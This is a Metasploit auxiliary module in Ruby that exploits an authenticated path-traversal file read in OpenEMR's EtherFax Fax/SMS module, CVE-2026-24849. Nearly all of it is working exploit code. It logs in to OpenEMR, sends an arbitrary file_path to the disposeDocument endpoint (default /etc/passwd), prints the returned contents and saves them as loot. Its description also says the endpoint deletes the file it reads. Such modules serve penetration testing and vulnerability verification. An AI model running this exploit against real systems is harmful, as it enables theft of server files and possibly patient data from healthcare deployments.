##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read (EtherFax Fax/SMS)',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS
          (EtherFax) module of OpenEMR prior to 7.0.4 (CVE-2026-24849).
          EtherFaxActions::disposeDoc() takes the caller-supplied 'file_path' request
          parameter, checks file_exists(), and passes it straight to readfile() with no
          path canonicalization, allow-listing, or authorization check beyond holding a
          valid session. Any authenticated user can read arbitrary server-side files as
          the web-server user. Requires the Fax/SMS module enabled with EtherFax (or
          RingCentral) as the configured provider so AppDispatch instantiates a fax
          controller. Note: disposeDoc() unlinks the file after reading, so target
          root-owned files whose parent directory is not web-writable (e.g. /etc/passwd).
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username to authenticate as', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password for USERNAME', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'Absolute path of the server-side file to read', '/etc/passwd'])
      ]
    )
  end

  # Marker that proves we read /etc/passwd (default target); still useful even if
  # another file is requested, since we additionally print the raw body on success.
  CONFIRM_PATTERN = 'root:x:0:0'.freeze
  FAIL_MARKERS = [
    'login_screen.php?error=1',
    'login_screen.php',
    'Problem with download',
    'Site ID is missing',
    'session timeout'
  ].freeze

  def site
    datastore['SITE']
  end

  def fail_body?(body)
    return true if body.nil? || body.empty?

    FAIL_MARKERS.any? { |m| body.include?(m) }
  end

  # Seed a PHP session by hitting the login screen, then POST credentials.
  # Returns threaded cookies on success, nil on failure.
  def authenticate
    print_status('Seeding PHP session via login screen...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      # Fall back to the classic login screen path.
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
        'vars_get' => { 'site' => site }
      )
    end

    unless res
      print_error('No response while seeding session')
      return nil
    end

    cookies = res.get_cookies
    if cookies.nil? || cookies.empty?
      print_warning('No session cookie received from login screen; continuing anyway')
    end

    print_status("Logging in as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'].to_s,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login POST')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect failure only by markers, not by status code.
    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php?error=1')
      print_error('Login failed (redirected back to login screen)')
      return nil
    end

    # Refresh cookies; the session id rotates on successful auth.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Two-phase login (OpenEMR 7.0.3+): finalize by fetching main.php?token_main=...
    if location.include?('token_main')
      print_status('Finalizing authenticated session (token_main)...')
      fin = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, location.sub(%r{^https?://[^/]+}, '').sub(%r{^/}, '')),
        'cookie' => cookies
      )
      if fin
        fin_cookies = fin.get_cookies
        cookies = fin_cookies unless fin_cookies.nil? || fin_cookies.empty?
      end
    elsif !location.empty? && location.include?('main.php')
      # main.php without token_main is the session-timeout page -> not authenticated.
      print_warning('Login redirect lacked token_main; session may not be finalized')
    end

    print_good('Authentication appears successful')
    cookies
  end

  def run
    cookies = authenticate
    unless cookies
      print_error('Aborting: authentication failed')
      return
    end

    target_file = datastore['TARGETFILE']
    print_status("Requesting arbitrary file read: #{target_file}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(
        target_uri.path,
        'interface', 'modules', 'custom_modules', 'oe-module-faxsms', 'index.php'
      ),
      'cookie' => cookies,
      'vars_get' => {
        'site' => site,
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => target_file,
        'action' => 'download'
      }
    )

    unless res
      print_error('No response from vulnerable endpoint')
      return
    end

    body = res.body.to_s

    if fail_body?(body)
      reason =
        if body.include?('Site ID is missing')
          'Site ID is missing from session data (bad SITE or unauthenticated)'
        elsif body.include?('login_screen.php')
          'Session not authenticated (redirected to login)'
        elsif body.include?('Problem with download')
          'Target file not found or not readable by web-server user'
        elsif body.empty?
          'Empty response body'
        else
          'Response matched a failure marker'
        end
      print_error("Exploit did not return file contents: #{reason}")
      return
    end

    # For the default /etc/passwd target require the root line; otherwise accept
    # the disclosed non-empty, non-error body as the proof.
    if target_file == '/etc/passwd' && !body.include?(CONFIRM_PATTERN)
      print_error('Response did not contain the expected /etc/passwd marker; not confirmed')
      return
    end

    print_good("Arbitrary file read confirmed for #{target_file}:")
    body.each_line do |line|
      print_line("    #{line.chomp}")
    end

    path = store_loot(
      'openemr.file',
      'application/octet-stream',
      datastore['RHOST'],
      body,
      File.basename(target_file),
      "OpenEMR CVE-2026-24849 arbitrary file read: #{target_file}"
    )
    print_good("File contents saved to: #{path}")

    report_vuln(
      host: datastore['RHOST'],
      name: 'OpenEMR EtherFax Authenticated Arbitrary File Read (CVE-2026-24849)',
      refs: references,
      info: "Read #{target_file} via disposeDocument file_path parameter"
    )
  end
end